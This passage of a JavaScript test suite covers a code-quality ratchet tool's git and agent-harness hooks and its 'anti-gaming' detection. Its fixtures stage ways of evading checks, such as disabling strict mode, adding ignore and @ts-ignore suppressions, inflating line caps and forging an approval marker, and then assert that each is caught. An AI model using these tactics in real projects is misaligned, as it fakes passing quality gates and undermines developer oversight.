    fs.utimesSync(codexCfg, past, past);
    const codexMtimeBefore = fs.statSync(codexCfg).mtimeMs;
    const unCodexNoop = uninstallHarness('codex', { homeDir: fakeHome });
    assert.equal(unCodexNoop.removed, false);
    assert.equal(fs.statSync(codexCfg).mtimeMs, codexMtimeBefore, 'no-op Codex uninstall must not rewrite config.toml');

    // Reverse: Codex install + uninstall preserves 0600 and removes managed block cleanly
    installHarness('codex', { homeDir: fakeHome });
    if (process.platform !== 'win32') {
      assert.equal(fs.statSync(codexCfg).mode & 0o777, 0o600, 'Codex config.toml must stay 0600 after install');
    }
    const unCodexReal = uninstallHarness('codex', { homeDir: fakeHome });
    assert.equal(unCodexReal.removed, true);
    assert.equal(fs.readFileSync(codexCfg, 'utf8'), 'model = "gpt-5.4"\n');

    // No-op Git hook uninstall must not touch custom user pre-commit hook
    const repo = path.join(tmp, 'git-noop');
    initGitRepo(repo);
    const preCommit = path.join(repo, '.git', 'hooks', 'pre-commit');
    fs.writeFileSync(preCommit, '#!/bin/sh\necho "user hook"\n', { mode: 0o755 });
    fs.utimesSync(preCommit, past, past);
    const gitMtimeBefore = fs.statSync(preCommit).mtimeMs;
    const unGitNoop = uninstallGitHook(repo);
    assert.equal(unGitNoop.removed, false);
    assert.equal(fs.statSync(preCommit).mtimeMs, gitMtimeBefore, 'no-op git hook uninstall must not rewrite custom hook');
  });
});

test('P2 hardening: walkSourceFiles filter normalization, layout trackedOnly subdirs/skip, append-only sessions, and bounded hook stdin', async () => {
  await withTempDir(tmp => {
    // 1. walkSourceFiles(filterRelSet) normalizes '..' before checking roots/ignore and skips IGNORED_DIRS
    const walkRepo = path.join(tmp, 'walk-repo');
    fs.mkdirSync(path.join(walkRepo, 'src'), { recursive: true });
    fs.mkdirSync(path.join(walkRepo, 'ignored'), { recursive: true });
    fs.mkdirSync(path.join(walkRepo, 'vendor'), { recursive: true });
    fs.mkdirSync(path.join(walkRepo, 'dist'), { recursive: true });
    fs.writeFileSync(path.join(walkRepo, 'src', 'ok.js'), 'export const ok = 1;\n');
    fs.writeFileSync(path.join(walkRepo, 'ignored', 'secret.js'), 'export const s = 1;\n');
    fs.writeFileSync(path.join(walkRepo, 'vendor', 'lib.js'), 'export const v = 1;\n');
    fs.writeFileSync(path.join(walkRepo, 'dist', 'out.js'), 'export const d = 1;\n');

    const filtered = walkSourceFiles(
      walkRepo,
      ['src', '.'],
      ['.js'],
      ['ignored'],
      new Set(['src/../ignored/secret.js', 'vendor/lib.js', 'dist/out.js', 'src/ok.js'])
    );
    assert.deepEqual(filtered.map(f => relPath(walkRepo, f)), ['src/ok.js']);

    // Reverse: explicitly configured root inside an IGNORED_DIRS name still works
    const explicitDist = walkSourceFiles(walkRepo, ['dist'], ['.js'], [], new Set(['dist/out.js']));
    assert.deepEqual(explicitDist.map(f => relPath(walkRepo, f)), ['dist/out.js']);

    // 2. layout trackedOnly works in monorepo subdirs (ignores untracked, catches tracked) and skips safely when trackedSet is null
    const mono = path.join(tmp, 'mono');
    const subPkg = path.join(mono, 'packages', 'app');
    fs.mkdirSync(path.join(subPkg, 'src'), { recursive: true });
    fs.writeFileSync(path.join(subPkg, 'src', 'index.js'), 'export const x = 1;\n');
    initGitRepo(mono);
    execFileSync('git', ['add', '.'], { cwd: mono, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'chore: init mono'], { cwd: mono, stdio: 'ignore' });
    fs.writeFileSync(path.join(subPkg, 'scratch.txt'), 'untracked local note\n');

    const layoutCfg = {
      layout: {
        mode: 'error',
        rules: [{ id: 'clean-root', dir: '.', denyRootFiles: true, trackedOnly: true }],
        baseline: { 'clean-root': ['root-file:legacy.txt'] },
      },
    };
    const subMeas = measureLayout(subPkg, layoutCfg);
    assert.deepEqual(subMeas.currentLayout, {}, 'untracked file in monorepo subdir must be ignored by trackedOnly');
    assert.deepEqual(subMeas.layoutSkippedRules, []);

    // Adding a tracked loose file in subdir IS caught
    fs.writeFileSync(path.join(subPkg, 'bad.txt'), 'tracked loose\n');
    execFileSync('git', ['add', 'packages/app/bad.txt'], { cwd: mono, stdio: 'ignore' });
    const subTrackedMeas = measureLayout(subPkg, layoutCfg);
    assert.ok(subTrackedMeas.currentLayout['clean-root']?.includes('root-file:bad.txt'));

    // When trackedSet is unavailable (null), trackedOnly rule skips safely & preserves baseline (no false tighten)
    const unavailMeas = measureLayout(subPkg, layoutCfg, { trackedSet: null });
    assert.deepEqual(unavailMeas.layoutSkippedRules, ['clean-root']);
    const errs = [];
    const hints = [];
    const warns = [];
    evaluateLayout(unavailMeas, layoutCfg, errs, hints, warns);
    assert.equal(errs.length, 0);
    assert.equal(hints.length, 0, 'skipped trackedOnly rule must not emit cleaned tightenHints');
    assert.ok(warns.some(w => w.includes('skipped trackedOnly rule')));
    const nextCfg = structuredClone(layoutCfg);
    const changes = [];
    reconcileLayoutBaseline(nextCfg, unavailMeas, { mode: 'tighten' }, changes);
    assert.deepEqual(nextCfg.layout.baseline['clean-root'], ['root-file:legacy.txt'], 'skipped rule must preserve baseline');

    // 3. sessions.mjs append-only NDJSON preserves all touches across rapid multi-writes + compaction
    const sessRepo = path.join(tmp, 'sess-repo');
    fs.mkdirSync(path.join(sessRepo, 'src'), { recursive: true });
    initGitRepo(sessRepo);
    recordSessionTouch(sessRepo, 'sess-a', [path.join(sessRepo, 'src', 'a.ts')], { ownerPid: process.pid });
    recordSessionTouch(sessRepo, 'sess-a', [path.join(sessRepo, 'src', 'b.ts')], { ownerPid: process.pid });
    recordSessionTouch(sessRepo, 'sess-b', [path.join(sessRepo, 'src', 'c.ts')], { ownerPid: process.pid });
    const scopeA = resolveSessionHookScope(sessRepo, 'sess-a', new Set(['src/a.ts', 'src/b.ts', 'src/c.ts']));
    assert.deepEqual([...scopeA.scopedChanged].sort(), ['src/a.ts', 'src/b.ts']);

    // 4. Oversized >4 MiB hook stdin fails open immediately with exit 0 + valid allow output
    const hugePayload = JSON.stringify({
      cwd: walkRepo,
      hookEventName: 'PreToolUse',
      toolCall: { name: 'write_file', args: { Path: path.join(walkRepo, 'src', 'big.js'), Content: 'a'.repeat(4 * 1024 * 1024 + 4096) } },
    });
    const preBig = spawnSync(process.execPath, [path.join(REPO_ROOT, 'scripts', 'pre-edit-hook.mjs'), '--harness', 'antigravity'], {
      input: hugePayload, encoding: 'utf8', timeout: 5000,
    });
    assert.equal(preBig.status, 0);
    assert.deepEqual(JSON.parse(preBig.stdout), { decision: 'allow' });

    const stopBig = spawnSync(process.execPath, [path.join(REPO_ROOT, 'scripts', 'stop-hook.mjs'), '--harness', 'antigravity'], {
      input: hugePayload, encoding: 'utf8', timeout: 5000,
    });
    assert.equal(stopBig.status, 0);
    assert.deepEqual(JSON.parse(stopBig.stdout), {});
  });
});

test('Workstream #1: config anti-gaming in checkAntiGaming/runCheck and PR --base validation', async () => {
  const commitAll = (repo, msg) => {
    execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', msg], { cwd: repo, stdio: 'ignore' });
  };
  const runCli = (args, cwd = REPO_ROOT) =>
    spawnSync(process.execPath, [CLI_PATH, ...args], { cwd, encoding: 'utf8' });

  await withTempDir(tmp => {
    // 1. Direct disk/Bash config relaxations (bypassing PreToolUse) + negative guards
    const repo = path.join(tmp, 'disk-repo');
    initGitRepo(repo);
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    fs.mkdirSync(path.join(repo, 'fixtures'), { recursive: true });
    fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\n');
    fs.writeFileSync(
      path.join(repo, 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { strict: true } }, null, 2)
    );
    fs.writeFileSync(
      path.join(repo, 'fixtures', 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { strict: true } }, null, 2)
    );
    initConfig(repo);
    const cfgPath = path.join(repo, '.ratchet.json');
    const origCfg = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    origCfg.ignore = ['fixtures'];
    origCfg.fileSize.defaultMaxLines = 300;
    fs.writeFileSync(cfgPath, `${JSON.stringify(origCfg, null, 2)}\n`);
    commitAll(repo, 'init');

    // Negative: tightening .ratchet.json & strengthening tsconfig.json & ignored fixture pass cleanly
    const tightCfg = structuredClone(origCfg);
    tightCfg.fileSize.defaultMaxLines = 250;
    fs.writeFileSync(cfgPath, `${JSON.stringify(tightCfg, null, 2)}\n`);
    fs.writeFileSync(
      path.join(repo, 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { strict: true, noUncheckedIndexedAccess: true } }, null, 2)
    );
    fs.writeFileSync(
      path.join(repo, 'fixtures', 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { strict: false } }, null, 2)
    );
    fs.writeFileSync(
      path.join(repo, 'tsconfig.extra.json'),
      JSON.stringify({ compilerOptions: { strict: true } }, null, 2)
    );
    const tightRes = runCheck(repo, { readOnly: true });
    assert.equal(tightRes.ok, true, `expected tightening/strengthening to pass: ${tightRes.errors.join('; ')}`);

    // Positive: weakening .ratchet.json via disk/Bash is caught in full & changedOnly check
    const looseCfg = structuredClone(origCfg);
    looseCfg.fileSize.defaultMaxLines = 900;
    fs.writeFileSync(cfgPath, `${JSON.stringify(looseCfg, null, 2)}\n`);
    const looseRes = runCheck(repo, { readOnly: true });
    assert.equal(looseRes.ok, false);
    assert.ok(looseRes.errors.some(e => e.includes('[anti-gaming] .ratchet.json') && e.includes('fileSize.defaultMaxLines')));
    const looseChanged = runCheck(repo, { changedOnly: true, readOnly: true });
    assert.equal(looseChanged.ok, false);
    assert.ok(looseChanged.errors.some(e => e.includes('[anti-gaming] .ratchet.json')));

    // Restore .ratchet.json and test tsconfig.json weakening + deletion
    fs.writeFileSync(cfgPath, `${JSON.stringify(origCfg, null, 2)}\n`);
    fs.rmSync(path.join(repo, 'tsconfig.extra.json'), { force: true });
    fs.writeFileSync(
      path.join(repo, 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { strict: false } }, null, 2)
    );
    const tsWeak = runCheck(repo, { readOnly: true });
    assert.equal(tsWeak.ok, false);
    assert.ok(tsWeak.errors.some(e => e.includes('[anti-gaming] tsconfig.json') && e.includes('strict')));

    fs.rmSync(path.join(repo, 'tsconfig.json'));
    const tsDeleted = checkAntiGaming(repo, [], origCfg, null, relPath);
    assert.ok(tsDeleted.some(e => e.includes('[anti-gaming] tsconfig.json') && e.includes('deleting')));

    // Restore tsconfig.json and verify approveConfig -> runCheck & tightenConfig pass, further tamper fails
    fs.writeFileSync(
      path.join(repo, 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { strict: true } }, null, 2)
    );
    fs.writeFileSync(
      path.join(repo, 'src', 'app.ts'),
      '// ratchet-ignore-file\nexport const add = (a: number, b: number): number => a + b;\n'
    );
    approveConfig(repo);
    assert.equal(runCheck(repo, { readOnly: true }).ok, true, 'approved config must pass anti-gaming');
    const postApproveCfg = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    postApproveCfg.fileSize.defaultMaxLines = 240;
    fs.writeFileSync(cfgPath, `${JSON.stringify(postApproveCfg, null, 2)}\n`);
    assert.equal(runCheck(repo, { readOnly: true }).ok, true, 'tightening after approve must pass');
    postApproveCfg.fileSize.defaultMaxLines = 999;
    fs.writeFileSync(cfgPath, `${JSON.stringify(postApproveCfg, null, 2)}\n`);
    const postTamper = runCheck(repo, { readOnly: true });
    assert.equal(postTamper.ok, false, 'hand-tampering after approve must fail');
    assert.ok(postTamper.errors.some(e => e.includes('[anti-gaming] .ratchet.json')));
    // Restore clean HEAD
    execFileSync('git', ['checkout', '--', '.'], { cwd: repo, stdio: 'ignore' });
    tightenConfig(repo);
    execFileSync('git', ['checkout', '--', '.'], { cwd: repo, stdio: 'ignore' });

    // 2. Non-git repo: checkAntiGaming returns [] cleanly; --base fails loudly (exit 2)
    const nonGit = path.join(tmp, 'non-git');
    fs.mkdirSync(nonGit, { recursive: true });
    assert.deepEqual(checkAntiGaming(nonGit, [], { antiGaming: { enabled: true } }, null, relPath), []);
    const nonGitBase = runCli(['check', nonGit, '--base', 'main']);
    assert.equal(nonGitBase.status, 2);
    assert.match(nonGitBase.stderr, /fetch-depth:\s*0/i);

    // 3. PR branch scenarios with code-ratchet check --base main
    const prRepo = path.join(tmp, 'pr-repo');
    initGitRepo(prRepo);
    execFileSync('git', ['checkout', '-b', 'main'], { cwd: prRepo, stdio: 'ignore' });
    fs.mkdirSync(path.join(prRepo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(prRepo, 'tsconfig.json'), JSON.stringify({ compilerOptions: { strict: true } }, null, 2));
    // Create a legacy oversized function so boy-scout step-down against baseRef is also exercised
    const legacyBody = Array.from({ length: 215 }, (_, i) => `  const v${i} = ${i};`).join('\n');
    const legacyFn = `export function legacyBig(): number {\n${legacyBody}\n  return v0;\n}\n`;
    fs.writeFileSync(path.join(prRepo, 'src', 'legacy.ts'), legacyFn);
    fs.writeFileSync(path.join(prRepo, 'src', 'feat.ts'), 'export const greet = (name: string): string => `hi ${name}`;\n');
    initConfig(prRepo);
    commitAll(prRepo, 'base main');
    const mainCfgRaw = fs.readFileSync(path.join(prRepo, '.ratchet.json'), 'utf8');

    // 3a. Clean PR branch passes read-only with --json and --debt without mutating .ratchet.json
    execFileSync('git', ['checkout', '-b', 'feat/clean'], { cwd: prRepo, stdio: 'ignore' });
    fs.writeFileSync(path.join(prRepo, 'src', 'feat.ts'), 'export const greet = (n: string): string => `hello ${n}`;\n');
    commitAll(prRepo, 'clean feature update');
    const cleanPr = runCli(['check', prRepo, '--base', 'main', '--json', '--debt']);
    assert.equal(cleanPr.status, 0, cleanPr.stderr || cleanPr.stdout);
    const cleanPayload = JSON.parse(cleanPr.stdout);
    assert.equal(cleanPayload.ok, true);
    assert.equal(cleanPayload.baseRef, 'main');
    assert.ok(cleanPayload.mergeBase);
    assert.ok(cleanPayload.debt);
    assert.equal(fs.readFileSync(path.join(prRepo, '.ratchet.json'), 'utf8'), mainCfgRaw);

    // 3b. PR branch with committed .ratchet.json + tsconfig.json relaxation + suppression is caught
    execFileSync('git', ['checkout', '-b', 'feat/relax', 'main'], { cwd: prRepo, stdio: 'ignore' });
    const prCfg = JSON.parse(mainCfgRaw);
    prCfg.fileSize.defaultMaxLines = 2000;
    fs.writeFileSync(path.join(prRepo, '.ratchet.json'), `${JSON.stringify(prCfg, null, 2)}\n`);
    fs.writeFileSync(path.join(prRepo, 'tsconfig.json'), JSON.stringify({ compilerOptions: { strict: false } }, null, 2));
    fs.writeFileSync(
      path.join(prRepo, 'src', 'feat.ts'),
      '// eslint-disable-next-line no-console\nexport const greet = (n: string): string => n;\n'
    );
    commitAll(prRepo, 'sneaky relaxations');
    const relaxPr = runCli(['check', prRepo, '--base', 'main', '--json']);
    assert.equal(relaxPr.status, 1, `expected exit 1, got ${relaxPr.status}: ${relaxPr.stdout}`);
    const relaxPayload = JSON.parse(relaxPr.stdout);
    assert.ok(relaxPayload.errors.some(e => e.includes('[anti-gaming] .ratchet.json')));
    assert.ok(relaxPayload.errors.some(e => e.includes('[anti-gaming] tsconfig.json')));
    assert.ok(relaxPayload.errors.some(e => e.includes('[anti-gaming:suppression]') && e.includes('src/feat.ts')));

    // 3c. PR branch deleting .ratchet.json is caught
    execFileSync('git', ['checkout', '-b', 'feat/del-cfg', 'main'], { cwd: prRepo, stdio: 'ignore' });
    fs.rmSync(path.join(prRepo, '.ratchet.json'));
    commitAll(prRepo, 'delete ratchet config');
    const delCfgPr = runCli(['check', prRepo, '--base', 'main', '--json']);
    assert.equal(delCfgPr.status, 1);
    assert.ok(JSON.parse(delCfgPr.stdout).errors.some(e => e.includes('.ratchet.json: deleted')));

    // 3d. PR branch touching legacy oversized function triggers boy-scout step-down against baseRef
    execFileSync('git', ['checkout', '-b', 'feat/boyscout', 'main'], { cwd: prRepo, stdio: 'ignore' });
    const touchedBody = Array.from({ length: 215 }, (_, i) => `  const v${i} = ${i < 20 ? i + 100 : i};`).join('\n');
    fs.writeFileSync(
      path.join(prRepo, 'src', 'legacy.ts'),
      `export function legacyBig(): number {\n${touchedBody}\n  return v0;\n}\n`
    );
    commitAll(prRepo, 'touch legacy fn');
    const boyPr = runCli(['check', prRepo, '--base', 'main', '--json']);
    assert.equal(boyPr.status, 1);
    assert.ok(
      JSON.parse(boyPr.stdout).errors.some(e => e.includes('[boy-scout:function-size]') && e.includes('legacyBig')),
      `expected boy-scout step-down on PR diff, got: ${boyPr.stdout}`
    );

    // 3e. Unknown ref & unrelated orphan (simulating shallow clone missing merge-base) exit 2 with fetch-depth hint
    const badRef = runCli(['check', prRepo, '--base', 'refs/heads/does-not-exist']);
    assert.equal(badRef.status, 2);
    assert.match(badRef.stderr, /fetch-depth:\s*0/i);

    execFileSync('git', ['checkout', '--orphan', 'shallow-orphan'], { cwd: prRepo, stdio: 'ignore' });
    commitAll(prRepo, 'unrelated root');
    const noMergeBase = runCli(['check', prRepo, '--base', 'main']);
    assert.equal(noMergeBase.status, 2);
    assert.match(noMergeBase.stderr, /fetch-depth:\s*0/i);
  });
});

test('Workstream #1 verifier fixes: antiGaming self-disable bypass, hardcoding baseRef, marker trust/lifecycle & readOnly extraChecks', async () => {
  const commitAll = (repo, msg) => {
    execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', msg], { cwd: repo, stdio: 'ignore' });
  };
  const runCli = (args, cwd = REPO_ROOT) =>
    spawnSync(process.execPath, [CLI_PATH, ...args], { cwd, encoding: 'utf8' });

  await withTempDir(tmp => {
    // 1. [P0] Disabling antiGaming.enabled / toolSuppressions / toolchainConfig cannot bypass check or PR --base
    const p0Repo = path.join(tmp, 'p0-repo');
    initGitRepo(p0Repo);
    execFileSync('git', ['checkout', '-b', 'main'], { cwd: p0Repo, stdio: 'ignore' });
    fs.mkdirSync(path.join(p0Repo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(p0Repo, 'tsconfig.json'), JSON.stringify({ compilerOptions: { strict: true } }, null, 2));
    fs.writeFileSync(path.join(p0Repo, 'src', 'app.ts'), 'export const val: number = 1;\n');
    initConfig(p0Repo);
    const p0CfgPath = path.join(p0Repo, '.ratchet.json');
    const p0BaseCfg = JSON.parse(fs.readFileSync(p0CfgPath, 'utf8'));
    p0BaseCfg.fileSize.defaultMaxLines = 300;
    fs.writeFileSync(p0CfgPath, `${JSON.stringify(p0BaseCfg, null, 2)}\n`);
    commitAll(p0Repo, 'main base');

    execFileSync('git', ['checkout', '-b', 'feat/disable-antigaming'], { cwd: p0Repo, stdio: 'ignore' });
    const evilCfg = structuredClone(p0BaseCfg);
    evilCfg.antiGaming = { enabled: false, toolSuppressions: false, toolchainConfig: false };
    evilCfg.fileSize.defaultMaxLines = 99999;
    fs.writeFileSync(p0CfgPath, `${JSON.stringify(evilCfg, null, 2)}\n`);
    fs.writeFileSync(path.join(p0Repo, 'tsconfig.json'), JSON.stringify({ compilerOptions: { strict: false } }, null, 2));
    fs.writeFileSync(
      path.join(p0Repo, 'src', 'app.ts'),
      '// ratchet-ignore-file\n// @ts-ignore\nexport const val: number = 1;\n'
    );
    commitAll(p0Repo, 'disable antiGaming and weaken everything');
    const p0Pr = runCli(['check', p0Repo, '--base', 'main', '--json']);
    assert.equal(p0Pr.status, 1, `expected P0 bypass to be blocked, got: ${p0Pr.stdout}`);
    const p0Errs = JSON.parse(p0Pr.stdout).errors.join('\n');
    assert.match(p0Errs, /\[anti-gaming\] \.ratchet\.json.*antiGaming\.enabled/);
    assert.match(p0Errs, /\[anti-gaming\] tsconfig\.json/);
    assert.match(p0Errs, /\[anti-gaming:suppression\] src\/app\.ts/);
    assert.match(p0Errs, /ratchet-ignore-file/);

    // Negative: repo already committed with antiGaming.enabled=false at base stays opted out
    const optOutRepo = path.join(tmp, 'optout-repo');
    initGitRepo(optOutRepo);
    execFileSync('git', ['checkout', '-b', 'main'], { cwd: optOutRepo, stdio: 'ignore' });
    fs.mkdirSync(path.join(optOutRepo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(optOutRepo, 'src', 'a.ts'), 'export const a = 1;\n');
    initConfig(optOutRepo);
    const optCfg = JSON.parse(fs.readFileSync(path.join(optOutRepo, '.ratchet.json'), 'utf8'));
    optCfg.antiGaming = { enabled: false };
    fs.writeFileSync(path.join(optOutRepo, '.ratchet.json'), `${JSON.stringify(optCfg, null, 2)}\n`);
    commitAll(optOutRepo, 'already opted out');
    fs.writeFileSync(path.join(optOutRepo, 'src', 'a.ts'), '// ratchet-ignore-file\nexport const a = 2;\n');
    assert.equal(runCheck(optOutRepo, { readOnly: true }).ok, true);

    // 2. [P1] [boy-scout:hardcoding] honors stepCtx.baseRef under check --base
    const hcRepo = path.join(tmp, 'hc-repo');
    initGitRepo(hcRepo);
    execFileSync('git', ['checkout', '-b', 'main'], { cwd: hcRepo, stdio: 'ignore' });
    fs.mkdirSync(path.join(hcRepo, 'src'), { recursive: true });
    fs.writeFileSync(
      path.join(hcRepo, 'src', 'api.ts'),
      "export const API = 'http://localhost:4321/api';\nexport const ok = 1;\n"
    );
    initConfig(hcRepo);
    commitAll(hcRepo, 'base with legacy hardcoding');

    // Positive: PR branch edits the hardcoded line itself -> ERROR under --base main
    execFileSync('git', ['checkout', '-b', 'feat/hc-touch'], { cwd: hcRepo, stdio: 'ignore' });
    fs.writeFileSync(
      path.join(hcRepo, 'src', 'api.ts'),
      "export const API = 'http://localhost:4322/api';\nexport const ok = 1;\n"
    );
    commitAll(hcRepo, 'edit hardcoded line');
    const hcBlock = runCli(['check', hcRepo, '--base', 'main', '--json']);
    assert.equal(hcBlock.status, 1, `expected boy-scout:hardcoding block on PR diff, got: ${hcBlock.stdout}`);
    assert.ok(JSON.parse(hcBlock.stdout).errors.some(e => e.includes('[boy-scout:hardcoding]') && e.includes('src/api.ts')));

    // Negative: PR branch edits unrelated line only -> PASS with yellow-zone warning
    execFileSync('git', ['checkout', '-b', 'feat/hc-unrelated', 'main'], { cwd: hcRepo, stdio: 'ignore' });
    fs.writeFileSync(
      path.join(hcRepo, 'src', 'api.ts'),
      "export const API = 'http://localhost:4321/api';\nexport const ok = 2;\n"
    );
    commitAll(hcRepo, 'edit unrelated line');
    const hcWarn = runCli(['check', hcRepo, '--base', 'main', '--json']);
    assert.equal(hcWarn.status, 0, hcWarn.stdout);
    assert.ok(JSON.parse(hcWarn.stdout).warnings.some(w => w.includes('[boy-scout:hardcoding]') && w.includes('src/api.ts')));

    // 3. [P1] Forged & stale .git/code-ratchet-approved.json trust boundary and lifecycle
    const mkRepo = path.join(tmp, 'marker-repo');
    initGitRepo(mkRepo);
    fs.mkdirSync(path.join(mkRepo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(mkRepo, 'src', 'a.ts'), 'export const a = 1;\n');
    initConfig(mkRepo);
    const mkCfgPath = path.join(mkRepo, '.ratchet.json');
    const mkBaseCfg = JSON.parse(fs.readFileSync(mkCfgPath, 'utf8'));
    mkBaseCfg.fileSize.defaultMaxLines = 300;
    mkBaseCfg.boundaries = { mode: 'error', noCycles: true, rules: [], baseline: { edges: {}, cycles: [] } };
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(mkBaseCfg, null, 2)}\n`);
    commitAll(mkRepo, 'marker base');

    // Forged marker attempting to bless global defaultMaxLines / boundaries.mode / ignore / antiGaming is rejected
    const headSha = execFileSync('git', ['rev-parse', '--verify', 'HEAD'], { cwd: mkRepo, encoding: 'utf8' }).trim();
    const forgedCfg = structuredClone(mkBaseCfg);
    forgedCfg.fileSize.defaultMaxLines = 99999;
    forgedCfg.boundaries.mode = 'off';
    forgedCfg.ignore = ['src'];
    forgedCfg.antiGaming = { enabled: false };
    fs.writeFileSync(
      path.join(resolveGitDir(mkRepo), 'code-ratchet-approved.json'),
      JSON.stringify({ v: 1, baseHead: headSha, approvedRaw: `${JSON.stringify(forgedCfg, null, 2)}\n` })
    );
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(forgedCfg, null, 2)}\n`);
    const forgedRes = runCheck(mkRepo, { readOnly: true });
    assert.equal(forgedRes.ok, false, 'forged marker must not mask global cap/mode/ignore/antiGaming edits');
    const forgedErrs = forgedRes.errors.join('\n');
    assert.match(forgedErrs, /antiGaming\.enabled/);
    assert.match(forgedErrs, /ignore/);
    assert.match(forgedErrs, /fileSize\.defaultMaxLines/);
    assert.match(forgedErrs, /\(\+1 more\)/);
    // Verify boundaries.mode specifically is also rejected when forged alone
    const forgedBoundaries = structuredClone(mkBaseCfg);
    forgedBoundaries.boundaries.mode = 'off';
    fs.writeFileSync(
      path.join(resolveGitDir(mkRepo), 'code-ratchet-approved.json'),
      JSON.stringify({ v: 1, baseHead: headSha, approvedRaw: `${JSON.stringify(forgedBoundaries, null, 2)}\n` })
    );
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(forgedBoundaries, null, 2)}\n`);
    const forgedBoundaryRes = runCheck(mkRepo, { readOnly: true });
    assert.equal(forgedBoundaryRes.ok, false);
    assert.match(forgedBoundaryRes.errors.join('\n'), /boundaries\.mode/);

    // Official gen 24 -> 25 exact default cap upgrades pass after approveConfig,
    // while stricter custom caps raised to 200 or arbitrary 150 -> 201 raises remain blocked
    execFileSync('git', ['checkout', '--', '.'], { cwd: mkRepo, stdio: 'ignore' });
    fs.rmSync(path.join(resolveGitDir(mkRepo), 'code-ratchet-approved.json'), { force: true });
    const gen24Base = structuredClone(mkBaseCfg);
    gen24Base.engineGen = 24;
    gen24Base.functionSize = { enabled: true, defaultMaxLines: 150, tierMaxLines: { '.tsx': 250, '.jsx': 250 }, maxLines: {} };
    gen24Base.commit = { mode: 'strict', maxFiles: 15, maxLines: 800 };
    gen24Base.docSync = { mode: 'error', maxAgentDocLines: 150, blockHandoff: true, checkScripts: true, checkPaths: true, exclude: [], baseline: { paths: {}, scripts: {}, handoff: {}, bloat: {} } };
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(gen24Base, null, 2)}\n`);
    commitAll(mkRepo, 'gen24 exact defaults base');

    const gen25Cfg = structuredClone(gen24Base);
    gen25Cfg.engineGen = 25;
    gen25Cfg.functionSize.defaultMaxLines = 200;
    gen25Cfg.functionSize.tierMaxLines = { '.tsx': 300, '.jsx': 300 };
    gen25Cfg.commit.maxLines = 1000;
    gen25Cfg.docSync.maxAgentDocLines = 200;
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(gen25Cfg, null, 2)}\n`);
    approveConfig(mkRepo);
    assert.equal(runCheck(mkRepo, { readOnly: true }).ok, true, 'approved exact gen 24->25 default cap migration must pass');

    // Negative 1: arbitrary 150 -> 201 raise is still blocked even after approveConfig
    const overCfg = structuredClone(gen25Cfg);
    overCfg.functionSize.defaultMaxLines = 201;
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(overCfg, null, 2)}\n`);
    approveConfig(mkRepo);
    const overRes = runCheck(mkRepo, { readOnly: true });
    assert.equal(overRes.ok, false, 'approve must not allow raising official default 150 -> 201');
    assert.match(overRes.errors.join('\n'), /functionSize\.defaultMaxLines/);

    // Negative 2: same-gen (25 -> 25) cap raise (120 -> 200) is still blocked even after approveConfig
    execFileSync('git', ['checkout', '--', '.'], { cwd: mkRepo, stdio: 'ignore' });
    fs.rmSync(path.join(resolveGitDir(mkRepo), 'code-ratchet-approved.json'), { force: true });
    const sameGenStrictBase = structuredClone(gen25Cfg);
    sameGenStrictBase.functionSize.defaultMaxLines = 120;
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(sameGenStrictBase, null, 2)}\n`);
    commitAll(mkRepo, 'same-gen stricter custom 120 base');
    const raiseSameGen = structuredClone(sameGenStrictBase);
    raiseSameGen.functionSize.defaultMaxLines = 200;
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(raiseSameGen, null, 2)}\n`);
    approveConfig(mkRepo);
    const raiseSameGenRes = runCheck(mkRepo, { readOnly: true });
    assert.equal(raiseSameGenRes.ok, false, 'approve must not allow same-gen cap raise 120 -> 200');
    assert.match(raiseSameGenRes.errors.join('\n'), /functionSize\.defaultMaxLines/);

    // Clean slate + stale lifecycle after tightenConfig lowers an approved watermark on same HEAD
    execFileSync('git', ['checkout', '--', '.'], { cwd: mkRepo, stdio: 'ignore' });
    fs.rmSync(path.join(resolveGitDir(mkRepo), 'code-ratchet-approved.json'), { force: true });
    const makeLines = n => Array.from({ length: n }, (_, i) => `export const v${i} = ${i};`).join('\n') + '\n';
    fs.writeFileSync(path.join(mkRepo, 'src', 'big.ts'), makeLines(1040));
    const bigBaseCfg = JSON.parse(fs.readFileSync(mkCfgPath, 'utf8'));
    bigBaseCfg.fileSize.maxLines = { 'src/big.ts': 1041 };
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(bigBaseCfg, null, 2)}\n`);
    commitAll(mkRepo, 'add watermarked big.ts');

    // Grow big.ts to 1080 -> approveConfig raises watermark to 1081
    fs.writeFileSync(path.join(mkRepo, 'src', 'big.ts'), makeLines(1080));
    approveConfig(mkRepo);
    assert.equal(runCheck(mkRepo, { readOnly: true }).ok, true);
    // Shrink big.ts to 1060 -> tightenConfig lowers watermark & marker to 1061
    fs.writeFileSync(path.join(mkRepo, 'src', 'big.ts'), makeLines(1060));
    tightenConfig(mkRepo);
    const tightenedCfg = JSON.parse(fs.readFileSync(mkCfgPath, 'utf8'));
    assert.equal(tightenedCfg.fileSize.maxLines['src/big.ts'], 1061);
    // Attempting to relax watermark back up to old approved 1081 must FAIL
    tightenedCfg.fileSize.maxLines['src/big.ts'] = 1081;
    fs.writeFileSync(mkCfgPath, `${JSON.stringify(tightenedCfg, null, 2)}\n`);
    const staleRelaxRes = runCheck(mkRepo, { readOnly: true });
